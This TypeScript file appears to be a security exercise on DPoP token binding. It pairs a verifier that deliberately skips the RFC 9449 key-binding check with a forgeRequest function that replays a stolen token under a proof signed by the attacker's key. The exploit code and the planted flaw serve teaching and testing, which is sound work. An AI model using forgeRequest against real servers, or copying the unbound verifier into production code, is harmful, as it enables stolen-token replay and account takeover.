// A valid proof shows that someone holds some key. It says nothing about
// whose token this is until the server compares the proof's key with the key
// the token is bound to. verifyRequest below checks the token, the proof's
// signature, htm, htu, iat and ath, and never compares the two keys.
//
// Attack: a thief with a stolen DPoP-bound token signs fresh proofs with a
// key of their own. RFC 9449 section 6: "Resource servers supporting DPoP
// MUST ensure that the public key from the DPoP proof matches the one bound
// to the access token." This verifier skips that check.
//
//	const sig = await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, key, bytes);
//
// TODO:
//  1. In forgeRequest, add the ath claim (base64url SHA-256 of the token)
//     and sign the proof with the attacker's private key, so verifyRequest
//     accepts a stolen token with a proof the thief made.
import type { webcrypto } from "node:crypto";

type Json = Record<string, unknown>;

const b64u = (data: string | ArrayBuffer): string =>
	Buffer.from(typeof data === "string" ? new TextEncoder().encode(data) : new Uint8Array(data)).toString("base64url");
const sha256 = async (text: string): Promise<string> => b64u(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text)));
const decode = (segment: string): Json => JSON.parse(Buffer.from(segment, "base64url").toString("utf8")) as Json;

export async function forgeRequest(
	stolenToken: string,
	attacker: webcrypto.CryptoKeyPair,
	url: string,
	nowSeconds: number,
): Promise<Request> {
	const { kty, crv, x, y } = await crypto.subtle.exportKey("jwk", attacker.publicKey);
	const header = { typ: "dpop+jwt", alg: "ES256", jwk: { kty, crv, x, y } };
	const claims = { jti: crypto.randomUUID(), htm: "GET", htu: url, iat: nowSeconds, ath: await sha256(stolenToken) };
	const input = `${b64u(JSON.stringify(header))}.${b64u(JSON.stringify(claims))}`;
	const signature = await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, attacker.privateKey, new TextEncoder().encode(input));
	return new Request(url, { headers: { authorization: `DPoP ${stolenToken}`, dpop: `${input}.${b64u(signature)}` } });
}

export interface Resource {
	origin: string;
	audience: string;
	issuer: string;
	issuerKey: CryptoKey;
	now: () => number;
}

async function verifyEs256(jws: string, key: CryptoKey): Promise<[Json, Json]> {
	const [h = "", p = "", s = ""] = jws.split(".");
	const ok = await crypto.subtle.verify(
		{ name: "ECDSA", hash: "SHA-256" },
		key,
		Buffer.from(s, "base64url"),
		new TextEncoder().encode(`${h}.${p}`),
	);
	if (!ok) throw new Error("signature does not verify");
	return [decode(h), decode(p)];
}

/** The vulnerable verifier: every check but the binding. */
export async function verifyRequest(request: Request, resource: Resource): Promise<Json> {
	const token = /^DPoP (\S+)$/.exec(request.headers.get("authorization") ?? "")?.[1];
	const dpop = request.headers.get("dpop");
	if (token === undefined || dpop === null) throw new Error("missing DPoP credentials");
	const now = resource.now() / 1000;

	const [tokenHeader, tokenClaims] = await verifyEs256(token, resource.issuerKey);
	if (tokenHeader.typ !== "at+jwt" || tokenClaims.iss !== resource.issuer || tokenClaims.aud !== resource.audience)
		throw new Error("token refused");
	if (typeof tokenClaims.exp !== "number" || tokenClaims.exp <= now) throw new Error("token expired");

	const proofHeader = decode(dpop.split(".")[0] ?? "");
	if (proofHeader.typ !== "dpop+jwt" || proofHeader.alg !== "ES256") throw new Error("proof typ or alg refused");
	const proofKey = await crypto.subtle.importKey(
		"jwk",
		proofHeader.jwk as webcrypto.JsonWebKey,
		{ name: "ECDSA", namedCurve: "P-256" },
		false,
		["verify"],
	);
	const [, proof] = await verifyEs256(dpop, proofKey);
	if (proof.htm !== request.method) throw new Error("htm mismatch");
	if (proof.htu !== `${resource.origin}${new URL(request.url).pathname}`) throw new Error("htu mismatch");
	if (typeof proof.iat !== "number" || now - proof.iat > 60 || proof.iat - now > 5) throw new Error("proof is not fresh");
	if (proof.ath !== (await sha256(token))) throw new Error("ath mismatch");
	return tokenClaims;
}
